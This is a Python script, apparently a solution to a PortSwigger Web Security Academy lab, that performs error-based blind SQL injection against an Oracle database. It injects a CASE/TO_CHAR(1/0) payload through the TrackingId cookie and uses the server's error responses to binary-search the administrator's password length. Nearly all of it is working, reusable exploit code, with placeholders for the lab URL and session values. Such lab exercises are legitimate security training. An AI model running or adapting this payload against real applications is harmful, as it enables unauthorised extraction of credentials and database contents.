#!/usr/bin/env python3
"""
Error-Based Blind SQL Injection - Password Length Finder
PortSwigger Web Security Academy - Blind SQL injection with conditional errors

Oracle DB payload: '||(SELECT CASE WHEN <condition> THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
True  → 500 Internal Server Error  (division by zero triggered)
False → 200 OK                     (condition not met)
"""

import re
import sys
import requests

TARGET_URL  = "https://<LAB-ID>.web-security-academy.net"
SESSION     = "<your-session-cookie>"
TRACKING_ID = "<your-tracking-id>"

# ---------- helpers ----------

def get_csrf(session: requests.Session) -> str:
    resp = session.get(f"{TARGET_URL}/login", cookies={"session": SESSION})
    m = re.search(r'name="csrf"\s+value="([^"]+)"', resp.text)
    if not m:
        raise RuntimeError("CSRF token not found")
    return m.group(1)

def inject(session: requests.Session, condition: str) -> bool:
    """
    Wraps `condition` in the Oracle error-based CASE payload.
    Returns True when the condition holds (500 response).
    """
    payload = (
        f"{TRACKING_ID}'"
        f"||(SELECT CASE WHEN {condition} THEN TO_CHAR(1/0) ELSE '' END"
        f" FROM users WHERE username='administrator')||'"
    )
    cookies = {"TrackingId": payload, "session": SESSION}
    csrf    = get_csrf(session)
    data    = {"csrf": csrf, "username": "administrator", "password": "x"}

    resp = session.post(
        f"{TARGET_URL}/login",
        cookies=cookies,
        data=data,
        allow_redirects=False,
    )
    return resp.status_code == 500

# ---------- length finder ----------

def get_length(session: requests.Session, max_len: int = 50) -> int:
    print("[*] Determining password length...")
    lo, hi = 1, max_len
    while lo <= hi:
        mid = (lo + hi) // 2
        if inject(session, f"LENGTH(password)>{mid}"):
            lo = mid + 1
        elif inject(session, f"LENGTH(password)={mid}"):
            print(f"[+] Password length = {mid}")
            return mid
        else:
            hi = mid - 1
    print(f"[-] Could not determine exact length, best estimate: {lo}")
    return lo

# ---------- main ----------

def main():
    session = requests.Session()
    session.headers.update({
        "User-Agent": (
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml",
    })

    length = get_length(session)

    print(f"\n{'='*40}")
    print(f"[+] Administrator password length: {length}")
    print(f"{'='*40}")

if __name__ == "__main__":
    main()
